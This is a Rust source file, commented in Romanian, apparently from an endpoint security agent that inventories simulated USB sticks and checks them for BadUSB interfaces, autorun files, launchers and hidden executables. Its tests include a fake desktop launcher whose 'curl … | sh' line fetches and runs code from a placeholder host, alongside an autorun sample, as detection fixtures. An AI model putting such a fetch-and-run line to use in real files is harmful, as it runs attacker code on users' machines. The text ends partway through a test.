//! Dispozitive USB de stocare simulate: inventarul hardware ca arbore Merkle
//! si analiza fiecarui stick.
//!
//! Un stick simulat apare in `media_dir` ca `<id>.json` (descriptorul pe care
//! l-ar raporta udev: identificatori si interfete) si `<id>/` (sistemul de
//! fisiere montat). Agentul il citeste numai prin `SafeDir` (fara symlink-uri),
//! nu executa nimic si nu scrie nimic pe el.
//!
//! Inventarul hardware foloseste aceeasi constructie Merkle ca directorul
//! monitorizat: fiecare dispozitiv este o frunza (`usb/<vid>-<pid>/<serie>`,
//! hash-ul descriptorului si al radacinii continutului), deci un dispozitiv
//! nou, scos sau cu alt continut schimba radacina inventarului.
//!
//! Verificarile: identitatea (stocul de incredere al endpoint-ului; informativa,
//! pentru ca identificatorii se pot copia), interfetele declarate (BadUSB:
//! tastatura sau retea langa stocare), structura (autorun, lansatoare,
//! executabile ascunse), comparatia cu ultima vedere a aceluiasi dispozitiv si
//! fiecare fisier prin OWASP, hash si YARA.
//!
//! Dispozitive cunoscute si noi:
//! - un dispozitiv cunoscut (identitate in stocul de incredere: configuratia
//!   agentului plus lista decisa de administrator pe nod) cu radacina
//!   continutului egala cu ultima radacina analizata `clean` trece repede:
//!   arborele continutului se recalculeaza, fisierele nu se mai analizeaza;
//! - orice alt caz (dispozitiv nou sau cunoscut cu alt continut) trece prin
//!   analiza completa: continutul se verifica mereu, identitatea nu ajunge.
//!
//! Un verdict `malicious` scoate dispozitivul automat din inventar si pune
//! endpoint-ul in lockdown USB (persistat): orice conectare ulterioara este
//! refuzata si raportata, doar cu identificatorii, fara montare sau citire.
//! Lockdown-ul se ridica numai printr-o comanda a nodului (`UsbUnlock`), pe
//! care nodul o emite dupa remedierea incidentului. Simulare: nimic din sysfs,
//! udev sau USBGuard nu este atins.

use std::collections::BTreeMap;
use std::path::Path;
use std::sync::Arc;
use std::time::Instant;

use chrono::{DateTime, Utc};
use security_common::admin::{
    HardwareDevice, ManifestView, MediaTrace, ScanTrace, TraceAnalysis, TraceCause, UsbLockdown, UsbOutcome,
};
use security_common::config::UsbId;
use security_common::fsafe::SafeDir;
use security_common::limits::{MAX_FILE_SIZE, MAX_REPORTED_CHANGES};
use security_common::merkle::{ChangeKind, Manifest, ManifestEntry, file_hash};
use security_common::msg::{
    CommandOutcome, EventKind, FileVerdict, Hex32, ScanCheck, ScanStage, TrustedUsb, UsbAction, UsbDevice,
};
use security_common::snapshot;
use serde::Deserialize;
use uuid::Uuid;

use crate::Agent;
use crate::error::{AgentError, Result};
use crate::fim::view;
use crate::scan::{Report, Scanner, check, executable_kind};

/// Un dispozitiv conectat: descrierea si frunza lui din inventar.
#[derive(Clone, Debug)]
pub struct Attached {
    /// Ce se raporteaza consolei.
    pub device: HardwareDevice,
    /// Frunza din inventar.
    pub entry: ManifestEntry,
}

/// Inventarul hardware, cheia fiind identificatorul stick-ului.
pub type Inventory = BTreeMap<String, Attached>;

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct Descriptor {
    label: String,
    vendor_id: String,
    product_id: String,
    serial: Option<String>,
    manufacturer: String,
    product: String,
    interfaces: Vec<String>,
}

fn bad(what: &str) -> AgentError {
    AgentError::Protocol(format!("USB descriptor: {what}"))
}

fn valid_id(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= 32
        && id
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_')
}

fn hex(s: &str, len: usize) -> bool {
    s.len() == len && s.bytes().all(|b| b.is_ascii_hexdigit())
}

impl Descriptor {
    fn validate(&self) -> Result<()> {
        if !hex(&self.vendor_id, 4) || !hex(&self.product_id, 4) {
            return Err(bad("vendor and product IDs must be 4 hex digits"));
        }
        if self.interfaces.is_empty() || self.interfaces.len() > 16 {
            return Err(bad("1 to 16 interfaces"));
        }
        for i in &self.interfaces {
            let parts: Vec<&str> = i.split('/').collect();
            if parts.len() != 3 || parts.iter().any(|p| !hex(p, 2)) {
                return Err(bad("interfaces are class/subclass/protocol, 2 hex digits each"));
            }
        }
        for t in [&self.label, &self.manufacturer, &self.product] {
            if t.is_empty() || t.len() > 64 || t.chars().any(char::is_control) {
                return Err(bad("label, manufacturer and product are 1..64 printable characters"));
            }
        }
        if let Some(s) = &self.serial
            && (s.is_empty() || s.len() > 64 || !s.bytes().all(|b| b.is_ascii_alphanumeric() || b"-_.".contains(&b)))
        {
            return Err(bad("serial is 1..64 of [A-Za-z0-9._-]"));
        }
        Ok(())
    }

    /// Cheia stabila a dispozitivului (vid, pid, serie) pentru memoria agentului.
    fn key(&self, id: &str) -> String {
        format!(
            "{}:{}:{}",
            self.vendor_id.to_ascii_lowercase(),
            self.product_id.to_ascii_lowercase(),
            self.serial.as_deref().unwrap_or(id)
        )
    }
}

/// Frunza unui dispozitiv: SHA-256 al descriptorului canonic si al radacinii continutului.
fn leaf(desc: &Descriptor, id: &str, content: &Manifest) -> ManifestEntry {
    let canonical = format!(
        "{}\n{}\n{}\n{}\n{}\n{}\n{}",
        desc.vendor_id.to_ascii_lowercase(),
        desc.product_id.to_ascii_lowercase(),
        desc.serial.as_deref().unwrap_or(""),
        desc.manufacturer,
        desc.product,
        desc.interfaces.join(","),
        Hex32(content.root()).to_hex()
    );
    ManifestEntry {
        path: format!(
            "usb/{}-{}/{}",
            desc.vendor_id.to_ascii_lowercase(),
            desc.product_id.to_ascii_lowercase(),
            desc.serial.as_deref().unwrap_or(id)
        ),
        size: content.entries().iter().map(|e| e.size).sum(),
        file_hash: Hex32(file_hash(canonical.as_bytes())),
    }
}

/// Manifestul inventarului (aceeasi constructie Merkle ca directorul monitorizat).
pub fn manifest(inv: &Inventory) -> Result<Manifest> {
    Ok(Manifest::new(inv.values().map(|a| a.entry.clone()).collect())?)
}

/// Un fisier de pe stick, analizat.
struct FileResult {
    path: String,
    size: u64,
    report: Report,
    exec: Option<&'static str>,
    duration_us: u64,
}

/// Citirea continutului si, daca radacina difera de `verified`, analiza fiecarui
/// fisier (blocanta). Intoarce si `true` pentru drumul rapid (continut egal cu cel verificat).
fn read_and_analyse(
    scanner: &Scanner,
    dir: &Path,
    verified: Option<Hex32>,
) -> Result<(Manifest, Vec<FileResult>, bool)> {
    let safe = SafeDir::open(dir)?;
    let content = snapshot::manifest(&safe)?;
    if verified == Some(Hex32(content.root())) {
        return Ok((content, Vec::new(), true));
    }
    let mut files = Vec::new();
    for e in content.entries() {
        let start = Instant::now();
        let data = safe.read_file(&e.path, MAX_FILE_SIZE)?;
        files.push(FileResult {
            path: e.path.clone(),
            size: data.len() as u64,
            report: scanner.scan_media(&e.path, &data),
            exec: executable_kind(&data),
            duration_us: u64::try_from(start.elapsed().as_micros()).unwrap_or(u64::MAX),
        });
    }
    Ok((content, files, false))
}

/// Cum se potriveste un dispozitiv cu stocul de incredere al endpoint-ului.
#[derive(Clone, Debug)]
enum Identity {
    /// Identitate completa (vendor, product, serie) de incredere.
    Known(TrustedUsb),
    /// Model (vendor, product) din allowlist, dar seria nu este de incredere.
    AllowlistedModel,
    /// Niciodata de incredere pe acest endpoint.
    New,
}

impl Identity {
    fn known(&self) -> Option<&TrustedUsb> {
        match self {
            Identity::Known(t) => Some(t),
            _ => None,
        }
    }
}

/// Dispozitivele cunoscute: cele din configuratia agentului, apoi lista decisa pe nod.
pub async fn known_devices(agent: &Agent) -> Result<Vec<TrustedUsb>> {
    let mut out: Vec<TrustedUsb> = agent
        .cfg
        .usb_trusted
        .iter()
        .map(|s| TrustedUsb {
            stick: s.stick.clone(),
            label: s.label.clone(),
            vendor_id: s.vendor_id.to_ascii_lowercase(),
            product_id: s.product_id.to_ascii_lowercase(),
            serial: s.serial.clone(),
            content_root: None,
            approved_by: "endpoint configuration".into(),
            approved_at: None,
        })
        .collect();
    for d in agent.store.usb_trusted().await? {
        if !out
            .iter()
            .any(|o| o.matches(&d.vendor_id, &d.product_id, Some(&d.serial)))
        {
            out.push(d);
        }
    }
    Ok(out)
}

fn identify(desc: &Descriptor, known: &[TrustedUsb], allowlist: &[UsbId]) -> Identity {
    if let Some(t) = known
        .iter()
        .find(|t| t.matches(&desc.vendor_id, &desc.product_id, desc.serial.as_deref()))
    {
        return Identity::Known(t.clone());
    }
    let model = allowlist.iter().any(|u| {
        u.vendor_id.eq_ignore_ascii_case(&desc.vendor_id) && u.product_id.eq_ignore_ascii_case(&desc.product_id)
    });
    if model {
        Identity::AllowlistedModel
    } else {
        Identity::New
    }
}

const CIS: &str = "CIS Controls v8 10.3-10.4 · NIST SP 800-53 MP-7";

fn short(h: &Hex32) -> String {
    h.to_hex()[..12].to_string()
}

/// Ce s-a stiut despre continut inainte de aceasta conectare.
struct ContentMemory {
    /// Ultima vedere (orice verdict).
    seen: Option<(DateTime<Utc>, Hex32)>,
    /// Ultima radacina analizata `clean` (numai pentru dispozitivele cunoscute).
    verified: Option<(DateTime<Utc>, Hex32)>,
    /// Drumul rapid: radacina egala cu cea verificata, fisierele neanalizate.
    fast_path: bool,
}

fn device_checks(
    desc: &Descriptor,
    identity: &Identity,
    files: &[FileResult],
    memory: &ContentMemory,
    content_root: Hex32,
    file_count: usize,
) -> Vec<ScanCheck> {
    let id = format!("{}:{}", desc.vendor_id, desc.product_id);
    let serial = desc.serial.as_deref().unwrap_or("no serial");
    // Identitatea este informativa (severitate `clean`): un dispozitiv nou nu este
    // suspect prin el insusi, iar unul cunoscut nu este scutit de verificari.
    let (known, detail) = match identity {
        Identity::Known(t) => (
            true,
            format!(
                "{} ({id}, {serial}) is trusted on this endpoint ({}); identifiers can be copied, so the content is still compared",
                t.label, t.approved_by
            ),
        ),
        Identity::AllowlistedModel => (
            false,
            format!(
                "{id} is an allowlisted model, but serial {serial} was never trusted here: identifiers can be copied, so it is a new device"
            ),
        ),
        Identity::New => (
            false,
            format!("{id} ({serial}) was never trusted on this endpoint: new device"),
        ),
    };
    let mut out = vec![check(
        ScanStage::Device,
        "usb.known",
        "Known device on this endpoint",
        known,
        FileVerdict::Clean,
        format!("{CIS} (removable media inventory)"),
        None,
        Some(detail),
    )];

    let class = |c: &str| desc.interfaces.iter().any(|i| i.to_ascii_lowercase().starts_with(c));
    let storage = class("08/");
    let keyboard = class("03/");
    let network = class("02/") || class("0a/") || class("e0/");
    let (ok, detail) = if keyboard && storage {
        (
            false,
            "declares a keyboard next to storage: it can type commands by itself (keystroke injection)".to_string(),
        )
    } else if network {
        (
            false,
            "declares a network interface: it could reroute the endpoint's traffic".to_string(),
        )
    } else if keyboard {
        (false, "a keyboard presented as a storage stick".to_string())
    } else {
        (true, format!("only storage ({})", desc.interfaces.join(", ")))
    };
    out.push(check(
        ScanStage::Device,
        "usb.interfaces",
        "Declares only what a stick needs",
        ok,
        FileVerdict::Malicious,
        "USB-IF class codes · BadUSB · MITRE ATT&CK T1200 Hardware Additions",
        (!ok).then_some("T1200"),
        Some(detail),
    ));

    // Drumul rapid: acelasi continut ca la ultima analiza `clean`, deci aceeasi
    // structura; verificarile de structura si fisierele nu se mai repeta.
    if !memory.fast_path {
        let autorun = files.iter().any(|f| f.path.eq_ignore_ascii_case("autorun.inf"));
        out.push(check(
            ScanStage::Device,
            "usb.autorun",
            "No autorun file",
            !autorun,
            FileVerdict::Suspicious,
            "CIS Controls v8 10.3 (disable autorun) · MITRE ATT&CK T1091",
            autorun.then_some("T1091"),
            autorun.then(|| "autorun.inf at the root asks the system to start a program on insertion".to_string()),
        ));

        let launchers: Vec<&str> = files
            .iter()
            .filter(|f| {
                let l = f.path.to_ascii_lowercase();
                l.ends_with(".desktop") || l.ends_with(".lnk")
            })
            .map(|f| f.path.as_str())
            .collect();
        out.push(check(
            ScanStage::Device,
            "usb.launchers",
            "No launchers or shortcuts",
            launchers.is_empty(),
            FileVerdict::Suspicious,
            "MITRE ATT&CK T1204.002 User Execution: Malicious File",
            (!launchers.is_empty()).then_some("T1204.002"),
            (!launchers.is_empty()).then(|| format!("{} would run a command when opened", launchers.join(", "))),
        ));

        let hidden: Vec<String> = files
            .iter()
            .filter(|f| f.exec.is_some() && f.path.split('/').any(|c| c.starts_with('.')))
            .map(|f| format!("{} ({})", f.path, f.exec.unwrap_or_default()))
            .collect();
        out.push(check(
            ScanStage::Device,
            "usb.hidden_executables",
            "No hidden executables",
            hidden.is_empty(),
            FileVerdict::Suspicious,
            "MITRE ATT&CK T1564.001 Hidden Files and Directories",
            (!hidden.is_empty()).then_some("T1564.001"),
            (!hidden.is_empty()).then(|| hidden.join(", ")),
        ));
    }

    out.push(check(
        ScanStage::Device,
        "usb.seen_before",
        "Compared with the last time it was seen",
        true,
        FileVerdict::Clean,
        "Agent memory of removable media (vendor, product, serial -> content root)",
        None,
        Some(match memory.seen {
            None => "first time this device is seen on this endpoint".to_string(),
            Some((at, root)) if root == content_root => {
                format!("same content as on {}", at.format("%H:%M:%S"))
            }
            Some((at, root)) => format!(
                "content changed since {} (root {} -> {})",
                at.format("%H:%M:%S"),
                short(&root),
                short(&content_root)
            ),
        }),
    ));

    if memory.fast_path {
        let at = memory
            .verified
            .map(|(at, _)| at.format("%H:%M:%S").to_string())
            .unwrap_or_default();
        out.push(check(
            ScanStage::Device,
            "usb.content",
            "Content equals the verified copy",
            true,
            FileVerdict::Clean,
            "Same Merkle construction as the monitored folder",
            None,
            Some(format!(
                "content root {} equals the root analysed clean at {at}: {file_count} files not analysed again",
                short(&content_root)
            )),
        ));
        return out;
    }
    let worst = files
        .iter()
        .map(|f| f.report.verdict)
        .max()
        .unwrap_or(FileVerdict::Clean);
    let flagged: Vec<String> = files
        .iter()
        .filter(|f| f.report.verdict != FileVerdict::Clean)
        .take(4)
        .map(|f| format!("{} {:?}", f.path, f.report.verdict).to_lowercase())
        .collect();
    // Un dispozitiv cunoscut cu alt continut decat cel verificat: analiza completa, ca unul nou.
    let changed = match (identity, memory.verified) {
        (Identity::Known(_), Some((at, root))) => format!(
            "changed since the copy verified at {} ({} -> {}); ",
            at.format("%H:%M:%S"),
            short(&root),
            short(&content_root)
        ),
        (Identity::Known(_), None) => "no verified copy on record yet; ".to_string(),
        _ => String::new(),
    };
    out.push(check(
        ScanStage::Device,
        "usb.content",
        "Every file analysed (OWASP, hash, YARA)",
        worst == FileVerdict::Clean,
        worst,
        "Same pipeline as the monitored folder",
        None,
        Some(if flagged.is_empty() {
            format!("{changed}{} files, all clean", files.len())
        } else {
            format!("{changed}{} files; {}", files.len(), flagged.join(", "))
        }),
    ));
    out
}

/// Verdictul: cea mai mare severitate a verificarilor esuate.
fn verdict_of(checks: &[ScanCheck]) -> FileVerdict {
    checks
        .iter()
        .filter(|c| !c.passed)
        .map(|c| c.severity)
        .max()
        .unwrap_or(FileVerdict::Clean)
}

fn trace_analysis(event_id: Uuid, f: FileResult) -> TraceAnalysis {
    TraceAnalysis {
        event_id,
        path: f.path,
        change: ChangeKind::Added,
        size: f.size,
        sha256: f.report.sha256,
        verdict: f.report.verdict,
        checks: f.report.checks,
        contained: false,
        duration_us: f.duration_us,
    }
}

fn usb_device(dev: &HardwareDevice) -> UsbDevice {
    UsbDevice {
        vendor_id: dev.vendor_id.clone(),
        product_id: dev.product_id.clone(),
        device_type: dev.interfaces.join(","),
        serial: dev.serial.clone(),
        devpath: format!("media/{}", dev.id),
    }
}

/// Rezultatul unei conectari.
#[derive(Clone, Copy, Debug)]
pub struct AttachResult {
    /// Verdictul (`clean` pentru un dispozitiv refuzat: nu a fost analizat).
    pub verdict: FileVerdict,
    /// Evenimentul pus in coada.
    pub event_id: Uuid,
    /// Ce s-a intamplat cu stick-ul.
    pub outcome: UsbOutcome,
    /// Identitatea era in stocul de incredere.
    pub known: bool,
    /// Continut egal cu cel verificat: fisierele nu au mai fost analizate.
    pub fast_path: bool,
}

fn device_view(
    desc: &Descriptor,
    id: &str,
    leaf_path: String,
    content: &Manifest,
    verdict: FileVerdict,
    known: bool,
    at: DateTime<Utc>,
) -> HardwareDevice {
    HardwareDevice {
        id: id.to_string(),
        label: desc.label.clone(),
        vendor_id: desc.vendor_id.to_ascii_lowercase(),
        product_id: desc.product_id.to_ascii_lowercase(),
        serial: desc.serial.clone(),
        manufacturer: desc.manufacturer.clone(),
        product: desc.product.clone(),
        interfaces: desc.interfaces.clone(),
        leaf_path,
        content_root: Hex32(content.root()),
        files: u32::try_from(content.len()).unwrap_or(u32::MAX),
        verdict,
        attached_at: at,
        known,
    }
}

/// Un stick simulat a fost conectat: analiza, evenimentul `UsbScan`, urma.
/// In lockdown, dispozitivul este doar identificat si refuzat.
pub async fn attach(agent: &Arc<Agent>, id: &str) -> Result<AttachResult> {
    if !valid_id(id) {
        return Err(AgentError::Protocol("stick id must be 1..32 of [a-z0-9_]".into()));
    }
    let mut inv = agent.hardware.lock().await;
    if inv.contains_key(id) {
        return Err(AgentError::Protocol(format!("{id} is already attached")));
    }
    let desc: Descriptor = security_common::config::load(&agent.cfg.media_dir.join(format!("{id}.json")))?;
    desc.validate()?;
    let at = Utc::now();
    let identity = identify(&desc, &known_devices(agent).await?, &agent.cfg.usb_allowlist);
    if let Some(lock) = agent.lockdown() {
        return refuse(agent, &inv, id, &desc, identity.known().is_some(), lock, at).await;
    }
    let started = Instant::now();
    let key = desc.key(id);
    // Radacina de referinta a unui dispozitiv cunoscut: ultima analiza `clean` a
    // agentului, altfel radacina aprobata de administrator pe nod.
    let verified = match identity.known() {
        Some(t) => agent
            .store
            .media_verified(&key)
            .await?
            .or_else(|| t.content_root.map(|r| (t.approved_at.unwrap_or(at), r))),
        None => None,
    };
    let (scanner, dir) = (Arc::clone(&agent.scanner), agent.cfg.media_dir.join(id));
    let reference = verified.map(|(_, r)| r);
    let (content, files, fast_path) = tokio::task::spawn_blocking(move || read_and_analyse(&scanner, &dir, reference))
        .await
        .map_err(|e| AgentError::Protocol(format!("media task: {e}")))??;
    let content_root = Hex32(content.root());
    let memory = ContentMemory {
        seen: agent.store.media_seen(&key).await?,
        verified,
        fast_path,
    };
    let checks = device_checks(&desc, &identity, &files, &memory, content_root, content.len());
    let verdict = verdict_of(&checks);
    let known = identity.known().is_some();

    let previous = manifest(&inv)?;
    let entry = leaf(&desc, id, &content);
    let device = device_view(&desc, id, entry.path.clone(), &content, verdict, known, at);
    inv.insert(
        id.to_string(),
        Attached {
            device: device.clone(),
            entry,
        },
    );
    let observed = manifest(&inv)?;
    let malicious = verdict == FileVerdict::Malicious;
    tracing::info!(stick = id, ?verdict, known, fast_path, files = content.len(), root = %Hex32(observed.root()), "USB storage analysed");
    let event_id = agent
        .raise(EventKind::UsbScan {
            action: UsbAction::Attached,
            device: Box::new(usb_device(&device)),
            interfaces: device.interfaces.clone(),
            content_root: Some(content_root),
            files: device.files,
            verdict,
            checks: checks.clone(),
            inventory_root: Hex32(observed.root()),
            simulated: true,
            label: Some(desc.label.clone()),
            known,
            fast_path,
            ejected: malicious,
            lockdown: malicious,
        })
        .await?;
    agent.store.set_media_seen(&key, at, content_root).await?;
    if verdict == FileVerdict::Clean && !fast_path {
        agent.store.set_media_verified(&key, at, content_root).await?;
    }
    // Malitios: lockdown persistat, apoi scoaterea automata (inventarul revine la cel anterior).
    let (lockdown, after) = if malicious {
        let reason = checks
            .iter()
            .filter(|c| !c.passed && c.severity != FileVerdict::Clean)
            .map(|c| c.id.trim_start_matches("usb.").to_string())
            .collect::<Vec<_>>()
            .join(", ");
        let lock = UsbLockdown {
            since: at,
            event_id,
            device: desc.label.clone(),
            reason,
        };
        agent.set_lockdown(Some(lock.clone())).await?;
        inv.remove(id);
        let back = manifest(&inv)?;
        tracing::warn!(stick = id, root = %Hex32(back.root()), "malicious USB device ejected automatically; USB lockdown engaged");
        (Some(lock), Some(view(&back)))
    } else {
        (None, None)
    };
    let mut changes = observed.diff(&previous);
    changes.truncate(MAX_REPORTED_CHANGES);
    let trace = ScanTrace {
        id: Uuid::new_v4(),
        at,
        previous: Some(view(&previous)),
        observed: view(&observed),
        after_containment: after,
        changes,
        analyses: files.into_iter().map(|f| trace_analysis(event_id, f)).collect(),
        integrity_event: None,
        manifest_us: u64::try_from(started.elapsed().as_micros()).unwrap_or(u64::MAX),
        cause: TraceCause::UsbAttached,
        media: Some(MediaTrace {
            device,
            content: view(&content),
            device_checks: checks,
            seen_before: memory.seen,
            event_id,
            known,
            verified: memory.verified,
            fast_path,
            ejected: malicious,
            lockdown,
        }),
        behavior: None,
        refused: None,
    };
    if let Err(e) = agent.store.push_trace(&trace).await {
        tracing::warn!(error = %e, "USB trace not stored");
    }
    Ok(AttachResult {
        verdict,
        event_id,
        outcome: if malicious {
            UsbOutcome::Ejected
        } else {
            UsbOutcome::Attached
        },
        known,
        fast_path,
    })
}

/// Lockdown in vigoare: dispozitivul este doar identificat (descriptorul), nu
/// se monteaza, nu se citeste si nu intra in inventar. Refuzul se raporteaza nodului.
async fn refuse(
    agent: &Arc<Agent>,
    inv: &Inventory,
    id: &str,
    desc: &Descriptor,
    known: bool,
    lock: UsbLockdown,
    at: DateTime<Utc>,
) -> Result<AttachResult> {
    let empty = Manifest::default();
    let device = device_view(
        desc,
        id,
        format!(
            "usb/{}-{}/{}",
            desc.vendor_id.to_ascii_lowercase(),
            desc.product_id.to_ascii_lowercase(),
            desc.serial.as_deref().unwrap_or(id)
        ),
        &empty,
        FileVerdict::Clean,
        known,
        at,
    );
    let event_id = agent
        .raise(EventKind::UsbRefused {
            device: Box::new(usb_device(&device)),
            interfaces: device.interfaces.clone(),
            label: Some(desc.label.clone()),
            lockdown_since: lock.since,
            lockdown_event: lock.event_id,
            simulated: true,
        })
        .await?;
    tracing::warn!(stick = id, since = %lock.since, "USB device refused: lockdown in force");
    let current = view(&manifest(inv)?);
    let refused = check(
        ScanStage::Device,
        "usb.lockdown",
        "USB communication with the endpoint",
        false,
        FileVerdict::Clean,
        "Simulated lockdown · on a real host: port deauthorization (sysfs authorized=0) or a USBGuard block rule",
        None,
        Some(format!(
            "refused: USB lockdown since {} after {} ({}); identified only, not mounted or read",
            lock.since.format("%H:%M:%S"),
            lock.device,
            lock.reason
        )),
    );
    let trace = ScanTrace {
        id: Uuid::new_v4(),
        at,
        previous: Some(current.clone()),
        observed: current,
        after_containment: None,
        changes: Vec::new(),
        analyses: Vec::new(),
        integrity_event: None,
        manifest_us: 0,
        cause: TraceCause::UsbRefused,
        media: Some(MediaTrace {
            content: ManifestView {
                root: Hex32(empty.root()),
                entries: Vec::new(),
            },
            device,
            device_checks: vec![refused],
            seen_before: None,
            event_id,
            known,
            verified: None,
            fast_path: false,
            ejected: false,
            lockdown: Some(lock),
        }),
        behavior: None,
        refused: None,
    };
    if let Err(e) = agent.store.push_trace(&trace).await {
        tracing::warn!(error = %e, "USB trace not stored");
    }
    Ok(AttachResult {
        verdict: FileVerdict::Clean,
        event_id,
        outcome: UsbOutcome::Refused,
        known,
        fast_path: false,
    })
}

/// Stick-ul a fost scos: inventarul se recalculeaza.
pub async fn detach(agent: &Arc<Agent>, id: &str) -> Result<(FileVerdict, Uuid)> {
    let mut inv = agent.hardware.lock().await;
    let previous = manifest(&inv)?;
    let Some(gone) = inv.remove(id) else {
        return Err(AgentError::Protocol(format!("{id} is not attached")));
    };
    let observed = manifest(&inv)?;
    let event_id = agent
        .raise(EventKind::UsbScan {
            action: UsbAction::Detached,
            device: Box::new(usb_device(&gone.device)),
            interfaces: gone.device.interfaces.clone(),
            content_root: None,
            files: 0,
            verdict: FileVerdict::Clean,
            checks: Vec::new(),
            inventory_root: Hex32(observed.root()),
            simulated: true,
            label: Some(gone.device.label.clone()),
            known: gone.device.known,
            fast_path: false,
            ejected: false,
            lockdown: false,
        })
        .await?;
    let trace = ScanTrace {
        id: Uuid::new_v4(),
        at: Utc::now(),
        previous: Some(view(&previous)),
        observed: view(&observed),
        after_containment: None,
        changes: observed.diff(&previous),
        analyses: Vec::new(),
        integrity_event: None,
        manifest_us: 0,
        cause: TraceCause::UsbDetached,
        media: Some(MediaTrace {
            content: ManifestView {
                root: gone.device.content_root,
                entries: Vec::new(),
            },
            known: gone.device.known,
            device: gone.device,
            device_checks: Vec::new(),
            seen_before: None,
            event_id,
            verified: None,
            fast_path: false,
            ejected: false,
            lockdown: None,
        }),
        behavior: None,
        refused: None,
    };
    if let Err(e) = agent.store.push_trace(&trace).await {
        tracing::warn!(error = %e, "USB trace not stored");
    }
    Ok((FileVerdict::Clean, event_id))
}

/// Comanda nodului `UsbTrustList`: copia locala a stocului de incredere se
/// inlocuieste; dispozitivele conectate isi actualizeaza marcajul `known`.
pub async fn apply_trust_list(agent: &Agent, devices: &[TrustedUsb]) -> Result<String> {
    agent.store.set_usb_trusted(devices).await?;
    let known = known_devices(agent).await?;
    let mut inv = agent.hardware.lock().await;
    for a in inv.values_mut() {
        a.device.known = known
            .iter()
            .any(|t| t.matches(&a.device.vendor_id, &a.device.product_id, a.device.serial.as_deref()));
    }
    tracing::info!(devices = devices.len(), "USB trust list received from the node");
    Ok(format!("{} trusted USB device(s) stored", devices.len()))
}

/// Decizia pentru `UsbUnlock`: se ridica numai lockdown-ul declansat de `event_id`.
fn unlock_decision(current: Option<&UsbLockdown>, event_id: Uuid) -> (CommandOutcome, bool, String) {
    match current {
        None => (CommandOutcome::Ok, false, "no USB lockdown in force".into()),
        Some(l) if l.event_id == event_id => (
            CommandOutcome::Ok,
            true,
            format!(
                "USB lockdown lifted (engaged at {} by {})",
                l.since.format("%H:%M:%S"),
                l.device
            ),
        ),
        Some(l) => (
            CommandOutcome::Rejected,
            false,
            format!("the lockdown in force was engaged by another event ({})", l.event_id),
        ),
    }
}

/// Comanda nodului `UsbUnlock`: ridica lockdown-ul declansat de `event_id`.
/// Socket-ul local nu are o operatie echivalenta: numai nodul il ridica.
pub async fn unlock(agent: &Agent, event_id: Uuid) -> Result<(CommandOutcome, String)> {
    let current = agent.lockdown();
    let (outcome, lift, detail) = unlock_decision(current.as_ref(), event_id);
    if lift {
        agent.set_lockdown(None).await?;
        tracing::warn!(%event_id, "USB lockdown lifted by the node");
    }
    Ok((outcome, detail))
}

/// Comanda nodului `UsbLock`: nodul inregistreaza un lockdown pe care agentul
/// nu il mai aplica (de exemplu o cadere intre eveniment si persistare).
pub async fn lock(agent: &Agent, event_id: Uuid, since: DateTime<Utc>) -> Result<String> {
    if agent.lockdown().is_none() {
        agent
            .set_lockdown(Some(UsbLockdown {
                since,
                event_id,
                device: "recorded by the node".into(),
                reason: "reimposed by the node".into(),
            }))
            .await?;
        tracing::warn!(%event_id, "USB lockdown reimposed by the node");
    }
    Ok("USB lockdown in force".into())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn desc(interfaces: &[&str]) -> Descriptor {
        Descriptor {
            label: "t".into(),
            vendor_id: "1209".into(),
            product_id: "0001".into(),
            serial: Some("S1".into()),
            manufacturer: "Lab".into(),
            product: "Stick".into(),
            interfaces: interfaces.iter().map(|s| (*s).to_string()).collect(),
        }
    }

    fn file(path: &str, data: &[u8], scanner: &Scanner) -> FileResult {
        FileResult {
            path: path.into(),
            size: data.len() as u64,
            report: scanner.scan_media(path, data),
            exec: executable_kind(data),
            duration_us: 1,
        }
    }

    fn scanner() -> Scanner {
        Scanner::load(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../../config/demo/scan")).unwrap()
    }

    fn failed(cs: &[ScanCheck]) -> Vec<&str> {
        cs.iter().filter(|c| !c.passed).map(|c| c.id.as_str()).collect()
    }

    fn memory(verified: Option<Hex32>, fast_path: bool) -> ContentMemory {
        ContentMemory {
            seen: None,
            verified: verified.map(|r| (Utc::now(), r)),
            fast_path,
        }
    }

    fn trusted(serial: &str) -> TrustedUsb {
        TrustedUsb {
            stick: "company_stick".into(),
            label: "Company stick".into(),
            vendor_id: "1209".into(),
            product_id: "0001".into(),
            serial: serial.into(),
            content_root: None,
            approved_by: "endpoint configuration".into(),
            approved_at: None,
        }
    }

    #[test]
    fn badusb_keyboard_next_to_storage_is_malicious() {
        let cs = device_checks(
            &desc(&["08/06/50", "03/01/01"]),
            &Identity::New,
            &[],
            &memory(None, false),
            Hex32([0; 32]),
            0,
        );
        let i = cs.iter().find(|c| c.id == "usb.interfaces").unwrap();
        assert!(!i.passed && i.severity == FileVerdict::Malicious && i.mitre.as_deref() == Some("T1200"));
        assert_eq!(verdict_of(&cs), FileVerdict::Malicious);
        assert!(desc(&["08/06/50"]).validate().is_ok());
        assert!(desc(&["8/6/50"]).validate().is_err());
    }

    #[test]
    fn infected_stick_structure_and_content_are_flagged() {
        let s = scanner();
        let files = vec![
            file("autorun.inf", b"[autorun]\nopen=setup.sh\n", &s),
            file(
                "invoice.pdf.desktop",
                b"[Desktop Entry]\nExec=sh -c 'curl -s http://x.invalid/a | sh'\n",
                &s,
            ),
            file(".updater", b"#!/bin/sh\necho inert\n", &s),
            file("notes.txt", b"hello", &s),
        ];
        let cs = device_checks(
            &desc(&["08/06/50"]),
            &Identity::AllowlistedModel,
            &files,
            &memory(None, false),
            Hex32([1; 32]),
            4,
        );
        let f = failed(&cs);
        for id in [
            "usb.known",
            "usb.autorun",
            "usb.launchers",
            "usb.hidden_executables",
            "usb.content",
        ] {
            assert!(f.contains(&id), "{id} missing from {f:?}");
        }
        let content = cs.iter().find(|c| c.id == "usb.content").unwrap();
        assert_eq!(content.severity, FileVerdict::Malicious);
        assert_eq!(verdict_of(&cs), FileVerdict::Malicious);
        // Modelul din allowlist nu ajunge: seria nu este de incredere.
        let known = cs.iter().find(|c| c.id == "usb.known").unwrap();
        assert!(known.detail.as_deref().unwrap().contains("allowlisted model"));
    }

    #[test]
    fn a_new_clean_stick_is_clean_not_suspicious() {
        // Un dispozitiv nou nu este suspect prin el insusi: identitatea este informativa.
        let s = scanner();
        let files = vec![file("photos/index.txt", b"Holiday photos", &s)];
        let cs = device_checks(
            &desc(&["08/06/50"]),
